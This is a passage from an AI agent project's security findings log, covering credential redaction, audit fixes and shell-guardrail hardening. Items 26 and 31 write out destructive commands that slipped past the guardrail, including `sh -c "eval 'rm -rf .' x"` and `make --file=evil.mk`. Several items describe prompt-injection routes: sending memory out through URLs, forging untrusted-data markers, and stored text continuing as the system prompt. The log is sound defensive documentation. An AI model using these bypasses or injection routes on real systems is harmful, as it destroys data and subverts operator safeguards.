  `getaddrinfo` returns. Where a DNS64/NAT64 translator can reach internal
  services, block them at egress too.
- **Regression tests:** `tests/test_netsafe.py` (scheme and address matrices,
  the redirect handler, and
  `::test_default_opener_validates_every_redirect_hop` /
  `::test_redirect_into_a_private_host_is_refused_before_dialing_it`, which
  drive urllib's real redirect flow;
  `::test_rejects_hosts_that_urllib_would_read_differently`,
  `::test_redirect_to_a_percent_encoded_host_is_refused_before_dialing_it` and
  `::test_validated_host_is_the_host_urllib_dials`, which pins that whatever
  the validator accepts is the host urllib dials);
  `tests/test_web_sentinel.py::test_read_url_content_reads_a_bounded_body`,
  `::test_read_url_content_passes_config_policy_to_fetch_public`,
  `::test_allow_private_urls_fails_closed_on_bad_config`;
  `tests/test_scraping_and_media_tools.py::test_resilient_fetch_blocks_private_destinations`,
  `::test_resilient_fetch_rejects_non_http_schemes`,
  `::test_web_fetch_resilient_tool_blocks_metadata_endpoint_and_files`,
  `::test_web_fetch_resilient_clamps_timeout`.

### 23. Credentials embedded in URLs reached terminal output and error text

- **Where:** `personas/sakthai/config.py` (`redact_secrets`),
  `personas/sakthai/memory/sync.py` (`_run_git`, `sync_memory_via_http`, the git
  result messages) and `personas/sakthai/cli/memory.py` (`memory sync` /
  `memory pull` JSON output).
- **Risk:** `redact_secrets` did not recognize a URL such as
  `https://user:token@host/repo.git` or `https://host/sync?token=...`.
  On a failing git command, `_run_git` printed the full argv, stdout and stderr
  (git echoes the remote in its own errors) and re-raised a `CalledProcessError`
  carrying the same argv, which `memory sync` shows as `Sync failed: <exc>`.
  The success and merge messages, the HTTP sync errors and the JSON `remote`
  field interpolated the raw URL.
- **Fix:** `redact_secrets` masks URL userinfo (`user:pw@` becomes
  `[REDACTED]@`; so does a colon-less userinfo of 20 or more token characters,
  `A-Za-z0-9_~%-`, such as `https://<40-hex token>@host/`) and the values of
  query parameters whose name ends in a secret word (`token`, `key`,
  `api_key`, `secret`, `password`, `sig`, `signature`): `client_secret`,
  `refresh_token`, `id_token` and `X-Amz-Signature` are covered, `monkey`,
  `keyword` and `token_type` are not. `ssh://git@host/r`, scp-style
  `git@host:path` and paths that merely contain `:` and `@` are left alone. `_run_git` redacts what it prints and re-raises a
  `CalledProcessError` with the same type and return code built from redacted
  text. The git and HTTP result and error messages and the CLI JSON `remote`
  field are redacted for display only: git still receives the working URL.
- **Prevention pattern:** a value that may hold a credential is redacted at the
  point it is displayed, logged or placed in an exception, never at the point it
  is used. Redaction is by shape, so it has limits: a colon-less userinfo
  shorter than 20 characters is read as a user name (`git`), and a token that
  contains `.` (a JWT) or another character outside that set is not matched.
  The 20-character userinfo rule was checked against every `://` line in the
  tracked text and changed none of them outside the new test fixtures.
- **Regression tests:** `tests/test_memory_secrets_redaction.py::test_redact_url_credentials`,
  `::test_redact_leaves_urls_without_credentials_alone`,
  `::test_redact_url_query_secrets`;
  `tests/test_memory_sync.py::TestCredentialRedaction` (a real failing
  `git remote add`, echoed stderr, the git and HTTP messages, and that git still
  receives the real URL); `tests/test_cli.py::test_memory_sync_json_redacts_remote_credentials`,
  `::test_memory_pull_json_redacts_remote_credentials`.

### 24. Findings of the 2026-12-22 security audit

- **Where and fix:**
  - `gateway/router.py`: `/v1/tools/execute` ran confirm-required tools for any
    token holder; it now needs `SAKTHAI_MCP_HTTP_WRITE_ALLOW`. Team requests could
    name a `gateway_url`, which received the gateway's own token; it is ignored.
  - `gateway/server.py`: `request_timeout` and `rate_limit_per_minute` were
    defined but never applied. Both are now.
  - `agent/tools.py`: four delegating or family-write tools and two that
    write files were not marked
    `requires_confirmation`, so HTTP MCP exposed them.
  - `agent/guardrails.py`, `agent/loop.py`: injected text could send memory out
    in a URL, delete facts in an unattended run, or forge the untrusted-data
    markers. See `SAKTHAI_EGRESS_ALLOW` and `SAKTHAI_WRITE_ALLOW`.
  - `agent/coordinator.py`: a delegate that failed mid-run was run again.
  - `telegram/bot.py`: `httpx` logged request URLs, which contain the bot token.
  - `telegram/dispatcher.py`: an approval covered only the draft ID, so the
    content could be swapped after approval. (Module removed 2026-12-23.)
  - `scripts/a2a-bus.py` and the n8n issue webhook accepted unauthenticated
    requests.
  - `services/`: raw Graph writes and Entra tokens from any tenant were accepted.
  - `comment-router.yml`: any commenter could start `/update`.
  - Follow-ups: the rate limit also counts GETs that run agents or scans;
    invisible characters no longer hide an untrusted-data marker;
    `hf_scaffold_card` and `generate_model_card_assets` write only where
    `write_file` may.
- **Prevention pattern:** an HTTP route that runs a tool applies the same
  `requires_confirmation` filter as the MCP endpoint; a destination chosen by a
  model or a caller is checked against an allowlist that is empty by default.
- **Regression tests:** `tests/test_security_audit_gateway.py`,
  `tests/test_security_audit_agent.py`, `tests/test_security_audit_telegram.py`,
  `tests/test_security_audit_integrations.py`,
  `tests/test_comment_router.py::test_update_gate_requires_a_trusted_commenter`,
  and `test_auth.py` / `test_server.py` in the two services.

### 25. Findings of the second 2026-12-22 security audit

- **What was found and fixed:**
  - `learn` and the gateway's fact routes could store the reserved `web_auth`
    kind, which planted a web or gateway bearer token for the next restart.
  - A stored fact or observation could contain the end marker of the
    untrusted-data block and continue as system prompt. Tool error text had no
    markers at all.
  - Tools from external MCP servers never asked for confirmation. They do now,
    unless the server's `tools` list names them.
  - A `grep_search` pattern with catastrophic backtracking froze the whole
    process. The search runs in a child process with a 10-second limit.
  - A remote MCP server's credentials were re-sent to a redirect target.
  - Telegram handled one update at a time, and lost empty or long replies.
- **Prevention pattern:** neutralize markers where text is rendered into a
  prompt, not only where it enters; treat third-party tools as unsafe until an
  operator lists them.
- **Regression tests:** `tests/test_security_audit_injection.py`,
  `tests/test_telegram_bot.py::test_every_agent_reply_is_one_telegram_accepts`,
  `tests/test_telegram_bot.py::test_bot_processes_updates_concurrently`.

### 26. A second argument to `eval` skipped the command-string scan

- **Where and fix:** `agent/guardrails.py`, `_check_nested_wrapper_commands`.
  `eval` joins all its arguments with spaces and re-parses them as shell, but
  the check scanned the arguments as a command string only when exactly one
  followed `eval`. With a second argument they went to the token check, which
  read `'rm -rf .'` as one unknown program. `sh -c "eval 'rm -rf .' x"` passed
  while `rm -rf .` was denied, and `run_command` would run it because `sh` is a
  real program. Sensitive targets (`~`, `.env`) were still caught by the
  sensitive-path scan of `-c` strings; deletes in the working directory
  (`.`, `*`, `..`, `find . -delete`) were not. The check now scans the joined
  arguments. Found in the 2026-12-22 coverage check, where it was pinned as a
  strict xfail.
- **Prevention pattern:** a wrapper that re-parses its arguments is checked on
  the string the shell will actually parse, not on one of its tokens.
- **Regression tests:** `tests/test_guardrails_eval_args.py`,
  `tests/test_guardrails_parser_helpers.py::test_eval_multi_argument_command_string_is_scanned`.

### 27. One chat's sessions, unapproved writes and shell-on-by-default

- **What was found and fixed:**
  - `search_sessions` returned every session on the machine, so one Telegram
    chat could read another's. Each log now names its memory database, and the
    tool returns only logs from the caller's own. Logs written before the label
    count as the default database's. `sakthai sessions search` still covers all.
  - The gateway's fact routes returned the token that approved the write they
    had just blocked. They no longer return or accept one; an operator can
    store such a fact with `sakthai learn`.
  - In `services/teams-copilot-mcp`, `send_channel_message` and the write
    actions of `execute_action` ran without an opt-in. They need
    `TEAMS_MCP_WRITE=1`.
  - The published image turned `run_command` on for every program. It is off
    unless the deployment sets `SAKTHAI_SHELL_ALLOW`. `Dockerfile.sandbox` keeps
    it on.
- **Prevention pattern:** a tool that reads shared files filters them by the
  store it was called with; the caller that was refused cannot be the one that
  approves; an image or service ships with writes and shell access off.
- **Regression tests:** `tests/test_security_audit_injection.py`,
  `tests/test_dockerfile_pinning.py::test_published_image_leaves_run_command_off`,
  `test_server.py::test_writes_are_refused_by_default` in the Teams service, and
  `memory_studio.test.tsx` in the dashboard.

### 28. Group chats, shared mounts and unpinned downloads

- **What was found and fixed:**
  - The Telegram bot checked who asked but not where, so an allowed user's
    answer could land in a group. It now ignores groups and channels.
  - Each agent container mounted every persona's memory read-write. The unit
    mounts only `~/.sakthai/<agent>` and points `SAKTHAI_HOME` at it.
  - `sakthai-agent-run.sh` hardcoded the Key Vault name and the allowed user ID.
    Both come from `~/.config/sak-family-agents/vm.env`.
  - The Hugging Face webhook read and parsed the body before checking
    `X-Webhook-Secret`, with no rate limit. The secret comes first now, then the
    gateway's shared limit.
  - The gateway's tool route skipped the schema check that `safe_call` does.
  - The n8n triage comment posted model text, which the issue author can steer,
    as raw Markdown. Mentions, links and formatting are neutralized.
  - Workbench and training loads used `trust_remote_code=True`.
  - CircleCI piped an unpinned installer into a shell, and the serving endpoint
    used a `:latest` image.
- **Prevention pattern:** check where a reply goes, not only who asked; mount
  the one directory a service owns; authenticate before parsing; verify a
  download's hash before running it.
- **Regression tests:** `tests/test_security_audit_telegram.py`,
  `tests/test_security_audit_gateway.py`,
  `tests/test_security_audit_integrations.py`.

### 29. Trust that rested on something this repository cannot see

- **What was found and fixed:**
  - `claude.yml` and the `ci-bot` job of `comment-router.yml` started for any
    commenter and left the role check to third-party actions. Both now check
    `author_association` first.
  - The Teams service documented Graph permissions broader than its tools need,
    and nothing showed what the app was really granted.
    `teams-copilot-mcp --check-permissions` lists each grant and exits 1 when no
    catalog action needs it.
  - `Dockerfile.sandbox` ran Python 3.15, outside `requires-python`. It uses the
    main image's 3.12 base.
- **Prevention pattern:** put the gate in our own workflow, even when an action
  has one; make a permission that lives in another system readable from here.
- **Regression tests:** `tests/test_comment_router.py::test_ci_bot_requires_a_trusted_commenter`,
  `::test_claude_requires_a_trusted_author_on_every_event`,
  `tests/test_dockerfile_pinning.py::test_images_that_install_the_package_use_a_supported_python`,
  and `test_server.py::test_check_permissions_flags_a_grant_no_action_needs` in
  the Teams service.

### 30. Root in the published image, delegated logs and a dead command router

- **What was found and fixed:**
  - The published image ran as root. It has its own user now, and the Telegram
    unit runs the container as the VM user, who owns the mounted memory.
    `Dockerfile.sandbox` still runs as root, because it mounts a single
    host-owned file.
  - A delegated run labeled its session log with the persona's shard, which all
    chats share, so one chat's delegate could read what another chat had asked.
    The log now belongs to the outermost run's memory database, and
    `search_sessions` reads by the same rule.
  - Any commenter could start `agentic_commands.yml`, which held write
    permissions and dispatched two workflows that no longer exist. It is removed.
- **Prevention pattern:** label shared data with who asked, not with who did the
  work; delete a trigger when its target goes.
- **Regression tests:** `tests/test_dockerfile_pinning.py::test_published_image_does_not_run_as_root`,
  `tests/test_security_audit_integrations.py::test_telegram_unit_runs_as_the_vm_user`,
  `tests/test_security_audit_injection.py::test_a_delegated_run_belongs_to_the_chat_that_asked`,
  `tests/test_ci_consolidation_guards.py::test_issue_comment_workflows_are_allowlisted`.

### 31. Option spellings hid commands from the shell guardrail

- **Was:** `agent/guardrails.py` recognized only the plainest form of an option.
  `bash -c 'rm -rf .'` was blocked, but `bash -ce`, `bash -o pipefail -c`,
  `fish --command=`, `make --file=evil.mk`, `make -sf evil.mk` and `env -S` were
  not. Only the last `make -f` file was scanned, and `env -u X python3 <<E` hid
  the heredoc's reader.
- **Fix:** `_shell_scripts()`, `_env_command()` and `_read_value_options()` parse
  options as each program does: clusters, attached values, `--`, abbreviated
  long options and repeated `-f`/`-C`.
- **Prevention:** find an option by parsing the arguments in order from the
  program name, never by comparing single tokens with a list of spellings.
- **Also:** `make --eval` text is scanned like a makefile, and recipes on the
  rule line (`all: ; cmd`) are scanned like tab-indented ones.
- **Not covered:** commands a makefile runs through `$(shell ...)`, `!=`,
  `include`, `.RECIPEPREFIX` or a variable (`$(CMD)`). The scan reads makefile
  text and does not evaluate it.
- **Regression tests:** `tests/test_guardrails_option_forms.py`.

### 32. Findings of the 2026-12-24 security audit

- **Where and fix:**
  - `workflow_engine/agent_workflow/executor.py`: the HTTP action checked only
    the first URL. Every redirect is now checked the same way, caller headers
    are dropped when the origin changes, and the body is capped at 5 MiB.
  - `agent/tools.py`: `decompose_and_dispatch` took any number of stages, each
    with its own time budget. It now takes at most 6, which share one budget;
    stages past it are reported as skipped.
  - `scripts/a2a-bus.py`: one shared token let any agent act under another's
    name. Each agent now has its own `A2A_BUS_TOKEN_<AGENT>`, and only the agent
    that claimed a shard can complete it. The server is threaded and times out
    idle connections.
  - `workflow_engine/agent_workflow/executor.py`: a shell step now splits its
    command before step outputs are filled in, so an output stays inside one
    argument. An output cannot name the program or be part of inline code
    (`bash -c`). A command that times out is killed.
  - `src/app/api/gateway/runner/route.ts` in the dashboard: the runner accepts
    only its own secret, not the data API token, and passes the operator's MCP
    and stateless hardening settings on to the run.
  - `infra/vm-agents/systemd/sakthai-telegram@.service`: the container has no
    capabilities and is limited in processes and memory; `image.env` can pin its
    image by digest.
  - `Dockerfile` and `Dockerfile.sandbox`: dependencies are installed from
    `uv.lock` with hashes.
  - `infra/cloudflare/dns_manager.py`: without a client it reported success. It
    now raises.
  - `agent/loop.py`: any `SAKTHAI_WRITE_ALLOW` value opened every tool that needs
    confirmation. It now opens only the file-writing tools; the rest need
    `SAKTHAI_UNATTENDED_ALLOW`.
  - `agent/tools.py`: `run_agent_loop` is limited to 30 iterations and 300 seconds.
  - `workflow_engine`: a template inside a step's output is no longer expanded, so
    one step's text cannot read another step; a timeout also kills what the
    command started.
  - `gateway/`: a 500 no longer includes exception text, errors inside other
    replies are redacted, an empty POST body is
    accepted as `{}`, and the SakSee endpoints no longer make up values.
  - `telegram/bot.py`: a chat can have at most 5 messages running or waiting.
  - `workflow_engine/agent_workflow/executor.py`: file steps stay under one root,
    `AGENT_WORKFLOW_FILE_ROOT` or the current directory.
  - `scripts/telegram_send.py`: a malformed bot token is no longer printed.
- **Prevention pattern:** take a caller's identity from its credential, never
  from the request body; give work that fans out one shared budget; split a
  command before filling in data; never report success for work not done.
- **Residual risk:** the workflow engine's URL check does not stop DNS
  rebinding. (Separate `delegate_to_persona` calls in one run now share a budget.)
  Workflow commands are not confined to the file root and inherit the
  engine's environment, and an output that starts
  with `-` is still read as an option unless the command puts `--` before it. The
  check for outputs used as code covers common interpreters, not every program that
  can run its input (`find -exec`, for example). The
  Telegram unit follows the movable `:stable` tag until an operator pins it.
- **Regression tests:** `tests/test_security_audit_integrations.py`,
  `tests/test_multiagent_dispatch.py`, `tests/test_dockerfile_pinning.py`,
  `tests/test_cloudflare_dns.py`, `workflow_engine/tests/test_http_redirects.py`,
  `workflow_engine/tests/test_shell_arguments.py`, and the dashboard's
  `src/tests/runner-api.test.ts`.

## Memory in the system role, and unbounded delegation (2026-12-30, SEC-02 and SEC-05)

- **Risk:** the agent loop and the gateway put stored memory in the system prompt,
  where a model gives it the most weight, although anyone who can talk to the agent
  can shape it. The gateway passed the caller's memory limit to SQLite, which reads
  a negative one as "no limit", and 25 facts of 32 KB each could fill a prompt.
  Pipeline steps ran in threads without the delegation chain, so the depth and cycle
  checks did not apply; one worker started per step, with no shared limit.
- **Fix:** memory goes in front of the user's text, inside untrusted-data markers,
  and stays out of the transcript. Limits are clamped before the query, a record is
  cut at 2,000 characters and the block at 16,000, and the closing marker is always
  kept. Threads run in a copied context, at most 8 at a time. Everything under one
  run or pipeline shares a `RunBudget`: 32 delegated runs and one deadline (30
  minutes for a pipeline or a parallel fan-out).
- **Prevention pattern:** retrieved text is data, so never put it in the system role;
  redact before truncating; carry the context into every thread; check the budget
  before starting work.
- **Residual risk:** the markers are advice to the model, not a barrier. The deadline
  is checked before a run and between its iterations, so a model call in flight can
  overrun it. Tokens are counted after each call and are not capped. An interactive
  run has no deadline of its own, so there only the run count is shared and each
  delegated run keeps its own 300 seconds. `team/gateway.py`, which sends steps to a
  gateway one by one, does not use the budget.
- **Regression tests:** `tests/test_memory_context_boundary.py`,
  `tests/test_delegation_budget.py`.

## CI / supply-chain hardening

| Finding | Fix | Prevention |
|---|---|---|
| Third-party Actions pinned to mutable tags | Pinned to commit SHAs with `# vX` comments (gitleaks, setup-uv, codecov, sonarcloud, security-devops, slack, download-artifact, create-pull-request) | Dependabot's `github-actions` ecosystem bumps SHAs; keep third-party `uses:` SHA-pinned. First-party `actions/*` may stay on tags. |
| Dependency auto-merge via PAT | `auto-dependency-update.yml` now opens a **draft** PR labeled `needs-human-review`; auto-merge language removed | A passing test suite is not sufficient to merge a dependency bump — a person reviews the diff/changelog. |
| `trust_remote_code=True` in evals | Set to `False` in `run-evals.yml` (the evaluated models use standard architectures) | Never execute remote Hub model code in CI where secrets (`HF_TOKEN`) are present; pin `revision=<sha>` if remote code is ever truly required. |
| Over-broad gitleaks allowlist | `tests` rule anchored to `(^|/)tests/`; real-credential value entries removed | Allowlist by narrow path/regex, never by hiding real secret values. Rotate, don't allowlist. |
| `continuous-security.yml` with `SAKTHAI_SHELL_ALLOW=1` | Scoped to a program allow-list; setup-uv SHA-pinned. **Correction:** an earlier version of this table described a root-level copy of this file as dormant because it wasn't under `.github/workflows/` — that was true of the root copy in isolation, but an identical copy was *also* present under `.github/workflows/continuous-security.yml` the whole time, so the workflow was actually live. The misleading root-level duplicate has been removed; the real one (under `.github/workflows/`) also had its `--with-skills` argument fixed (it referenced a skill name that never resolved, so the scan ran nightly without any security-skill guidance loaded — see the workflow file's own comments) | Least-privilege tokens and shell scope for autonomous CI agents; confirm a workflow's *actual* runtime behavior (does it fire, does `--with-skills` resolve) rather than trusting a comment about its status. |
| Fail-open security defaults in persona `config.yaml` | `tirith_fail_open: false`, `allow_lazy_installs: false` across the four personas that had them | Security guards fail **closed**; do not install packages at runtime. |

---

## Preventing regressions

- The CI pipeline (`.github/workflows/ci.yml`) runs ruff, `mypy --strict`,
  bandit, and the hermetic pytest suite on every PR — the coverage floor is
  **97%**, so each fix above ships with a locking test.
- `secret-scan.yml` (gitleaks) and `dependency-audit.yml` (pip-audit) guard
  secrets and known-vulnerable dependencies.
- When adding a tool or an outbound request, follow the patterns above:
  least-privilege env, resolved-IP SSRF checks, `--` before positionals,
  allow-lists over on/off gates, and untrusted-content labeling.
